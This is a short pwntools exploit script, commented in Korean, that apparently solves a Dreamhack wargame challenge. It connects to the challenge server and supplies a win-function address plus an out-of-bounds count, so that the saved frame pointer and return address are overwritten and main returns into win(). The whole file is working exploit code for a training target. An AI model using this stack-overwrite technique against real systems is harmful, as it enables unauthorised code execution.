from pwn import *

# 드림핵 서버 접속
host = "host8.dreamhack.games"
port = 13917

# 서버에 연결
p = remote(host, port)

# win 함수의 주소 0x40125b
win_addr = 0x40125b


# 이름 입력 (scanf %15s 처리)
# 아무 문자열이나 보내서 name을 채운다.
p.sendlineafter("name: ", "dreamhack")

# hex value 입력 (value 변수에 저장됨)
p.sendlineafter("hex value: ", hex(win_addr))

# integer count 입력 (핵심 공격 지점)
# idx가 0, 1, 2(SFP), 3(RET)까지 순차적으로 win_addr를 덮어쓰도록 4를 입력한다.
p.sendlineafter("integer count: ", "4")

# main 함수가 종료(return 0)되면 조작된 주소에 의해 win()이 호출된다.
p.interactive()
